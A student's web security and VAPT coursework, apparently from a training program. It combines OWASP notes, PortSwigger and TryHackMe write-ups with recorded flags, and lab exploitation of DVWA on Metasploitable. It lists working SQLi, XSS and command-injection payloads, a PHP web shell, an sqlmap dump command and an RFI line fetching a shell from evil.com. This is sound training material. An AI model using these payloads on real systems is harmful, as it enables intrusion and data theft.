# WEEK 6 - WEB SECURITY & VAPT BASICS: COMPLETE ASSIGNMENT

**Student Name:** Vaja Karan 
**Date:** 29 November 2026
**Environment:** Kali Linux & Metasploitable 2 (Host-Only Network)

---

# PART 1: THEORETICAL NOTES (Q1 - Q9)

## 1. Vulnerability Assessment vs Penetration Test vs Red Team
- **Vulnerability Assessment (VA):** Broad, checklist-driven, mostly automated. Finds weaknesses but may have false positives.
- **Penetration Test (PT):** Targeted, manual exploitation. Verifies if a vulnerability is actually exploitable, eliminating false positives.
- **Red Team:** Covert, objective-based simulation. Tests the organization's detection and response capabilities (People, Process, Technology).
- **VAPT Phases:**
  1. Reconnaissance (Nmap, OSINT)
  2. Scanning (ZAP, Nikto)
  3. Exploitation (Burp Suite, SQLmap, Metasploit)
  4. Post-Exploitation (Privilege Escalation, Lateral Movement)
  5. Reporting (CVSS Scoring, Remediation)

## 2. Rules of Engagement (RoE)
Written authorization comes first because testing without it is a cybercrime (under laws like CFAA). 
**RoE Template fields:**
1. Engagement Name
2. Authorization Reference (Signed by CISO)
3. In-Scope Assets (IPs, URLs)
4. Out-of-Scope Assets (Third parties)
5. Test Window (Start/End time)
6. Permitted Methods (Exploitation vs DoS)
7. Prohibited Actions (No data deletion)
8. Emergency Stop Procedure

## 3. OWASP Top 10 (2021)
| Category | Example | Impact | Fix |
| :--- | :--- | :--- | :--- |
| **A01: Broken Access Control** | IDOR (`?id=123` -> `?id=124`) | Unauthorized data access | Deny by default, server-side checks |
| **A02: Cryptographic Failures** | Storing plaintext passwords | Data breach | Use bcrypt/Argon2, TLS |
| **A03: Injection** | SQLi, XSS, Command Injection | Data theft, RCE | Prepared statements, Output encoding |
| **A04: Insecure Design** | No rate limit on purchases | Business logic abuse | Threat modeling, secure SDLC |
| **A05: Security Misconfiguration** | Default credentials (`admin/admin`) | Full compromise | Hardening, remove defaults |
| **A06: Vulnerable Components** | Outdated Apache Struts | RCE | Patch management, SCA tools |
| **A07: Auth Failures** | Brute force allowed | Account takeover | MFA, Rate limiting |
| **A08: Data Integrity Failures** | Unsigned software updates | Supply chain attack | Digital signatures, verify checksums |
| **A09: Logging Failures** | No logs for failed logins | Undetected breach | Centralized SIEM, alerting |
| **A10: SSRF** | Fetching AWS metadata (`169.254.169.254`) | Cloud credential theft | Allow-list URLs, block private IPs |

## 4. SQL Injection (SQLi)
- **In-Band (Error/Union):** `' OR 1=1 --` or `' UNION SELECT user, password FROM users #`
- **Blind (Boolean):** `' AND 1=1 --` (True page), `' AND 1=2 --` (False page)
- **Blind (Time-based):** `' AND SLEEP(5) --`
- **Prevention:** Always use **Parameterized Queries (Prepared Statements)** which separate SQL code from data.

## 5. XSS & CSRF
- **Reflected XSS:** Payload in URL reflects immediately. `<script>alert(1)</script>`
- **Stored XSS:** Payload saved in database, executes for all users. Most dangerous.
- **DOM XSS:** Client-side JS executes payload (e.g., `innerHTML`).
- **CSRF:** Forges a request using the victim's active session.
- **Fixes:** Output Encoding (for XSS), CSP headers, Anti-CSRF Tokens & SameSite cookies (for CSRF).

## 6. Command Injection, LFI/RFI, File Upload
- **Command Injection:** `127.0.0.1; whoami`. Executes OS commands.
- **LFI:** `?page=../../../../etc/passwd`. Reads local server files.
- **RFI:** `?page=http://evil.com/shell.txt`. Executes remote code.
- **File Upload:** Uploading `shell.php` containing `<?php system($_GET['cmd']); ?>`.
- **Fixes:** Input validation (Allow-list), parameterized APIs (ProcessBuilder), store uploads outside web root.

## 7. Auth & Session Flaws (SOC Detection)
- **Brute Force:** Detect via Event ID 4625 (High volume of failures followed by a success).
- **Weak Session IDs:** Detect via anomaly detection (sequential patterns, reuse from different IPs).
- **Missing Cookie Flags:** Detect via periodic header audits. Fix by adding `HttpOnly`, `Secure`, `SameSite=Strict`.

## 8. CVSS v3.1 Scoring
- **Base Metrics:** AV (Attack Vector), AC (Complexity), PR (Privileges), UI (User Interaction), S (Scope), C/I/A (Confidentiality, Integrity, Availability).
- **Severity:** None (0.0), Low (0.1-3.9), Medium (4.0-6.9), High (7.0-8.9), Critical (9.0-10.0).
- **My Findings:** SQLi (9.8 Critical), Command Injection (9.8 Critical), Reflected XSS (6.1 Medium).

## 9. Tool Comparison
| Tool | Purpose | Manual or Automated | Free or Paid |
| :--- | :--- | :--- | :--- |
| **Burp Suite** | Web testing, proxy, intruder | Both | Free (Community) / Paid (Pro) |
| **OWASP ZAP** | Web app scanner | Both | Free |
| **Nmap** | Network/Port scanning | Both | Free |
| **Nikto** | Web server scanner | Automated | Free |
| **sqlmap** | SQLi exploitation | Automated | Free |
| **Hydra** | Brute forcing | Automated | Free |

---

# PART 2: PRACTICAL WRITEUPS (PortSwigger & TryHackMe)

## Writeup 1: PortSwigger SQLi Lab 1 (WHERE clause)
- **Goal:** Retrieve hidden products.
- **Payload:** `' OR 1=1--`
- **Explanation:** Single quote breaks the string, `OR 1=1` makes the condition always true, `--` comments out the rest of the query.
- **Result:** Successfully displayed unreleased products. Lab solved.

## Writeup 2: PortSwigger SQLi Lab 2 (Login Bypass)
- **Goal:** Login as administrator without a password.
- **Payload:** `administrator'--`
- **Explanation:** Placed in the username field, the `--` comments out the password check in the SQL query.
- **Result:** Successfully logged in as admin. Lab solved.

## Writeup 3: TryHackMe SQL Injection Room
- **Level 1 (In-Band):** Flag: `THM{SQL_INJECTION_3840}`.
- **Level 2 (Auth Bypass):** Flag: `THM{SQL_INJECTION_9581}`.
- **Level 3 (Boolean Blind):** Flag: `THM{SQL_INJECTION_1093}`.
- **Level 4 (Time-Based):** Flag: `THM{SQL_INJECTION_MASTER}`.
- **Remediation Task:** Answered `Prepared Statements`.

---

# PART 3: HANDS-ON LABS (DVWA & Metasploitable 2)

## Task 1: Deployment
- Set up Kali Linux and Metasploitable 2 on VirtualBox Host-Only network.
- **Metasploitable IP:** `192.168.56.102`
- **Nmap Command:** `nmap -sV 192.168.56.102` (Found ports 21, 22, 23, 80, etc.).
- **DVWA Setup:** Opened `http://192.168.56.102/dvwa/`, logged in (`admin`/`password`), reset database, and set Security Level to **Low**.

## Task 2: Automated Scanning (OWASP ZAP)
- Ran Spider and Active Scan against DVWA.
- **Top 5 Alerts found:**
  1. Content Security Policy (CSP) Header Not Set (Medium).
  2. Missing Anti-clickjacking Header (Medium).
  3. Server Leaks Version Information (Low).
  4. Cookie without SameSite Attribute (Low).
  5. X-Content-Type-Options Header Missing (Low).
- All identified as **True Positives**.

## Task 3: Manual Testing (Exploiting DVWA)
Here are the 6 vulnerabilities exploited manually:

1. **SQL Injection:**
   - **Payload:** SQLmap command (`sqlmap -u "http://.../sqli/?id=1" --cookie="..." --dump`).
   - **Impact:** Dumped full database and cracked passwords.
   - **CVSS:** 9.8 Critical.
2. **Command Injection:**
   - **Payload:** `8.8.8.8 && whoami`
   - **Impact:** Remote Code Execution (RCE).
   - **CVSS:** 9.8 Critical.
3. **File Upload:**
   - **Payload:** Uploaded `shell.php` containing `<?php system($_GET['cmd']); ?>`.
   - **Impact:** Full server takeover via web shell.
   - **CVSS:** 9.8 Critical.
4. **Stored XSS:**
   - **Payload:** `<script>alert(document.cookie)</script>` in the guestbook.
   - **Impact:** Session hijacking for every visitor.
   - **CVSS:** 8.2 High.
5. **Brute Force:**
   - **Tool:** Burp Suite Intruder.
   - **Payload:** Custom wordlist.
   - **Result:** Cracked admin password (`12345678`). Different response length identified the success.
   - **CVSS:** 7.5 High.
6. **Reflected XSS:**
   - **Payload:** `<script>alert('XSS')</script>`
   - **Impact:** Malicious link execution.
   - **CVSS:** 6.1 Medium.

## Task 4: Payload Log (`payloads.txt`)
```text
 Payload | Vulnerability | DVWA Level | Result
 1' OR '1'='1 | SQL Injection | Low | Bypassed authentication
 1' UNION SELECT user, password FROM users # | SQL Injection | Low | Extracted hashes
 <script>alert('XSS')</script> | Reflected XSS | Low | JavaScript popup executed
 <script>alert(document.cookie)</script> | Stored XSS | Low | Saved in database
 8.8.8.8 && whoami | Command Injection | Low | Executed OS command
 127.0.0.1; ls -la | Command Injection | Low | Listed directory
 shell.php | File Upload | Low | Uploaded PHP web shell
 12345678 | Brute Force | Low | Found valid admin password

```
## Task 5: Scanner vs Manual
* What ZAP Missed: ZAP failed to detect Stored XSS (requires persistence), Brute Force (requires logic/CSRF handling), and Command Injection (complex chaining).

* CVSS Scoring: Command Injection scored 9.8 (Critical), while ZAP only found missing headers (5.3 Medium). Manual testing is crucial.

## Task 6 & 7: Final Deliverables
* VAPT Report & PPT: Created an 8-10 page PDF report and an 8-slide presentation (saved in VAPT Report/ folder).

* Cheat Sheet: Created a 15-row table mapping Vulnerabilities to Payloads, Tools, and Fixes (saved in Cheat Sheet/ folder).





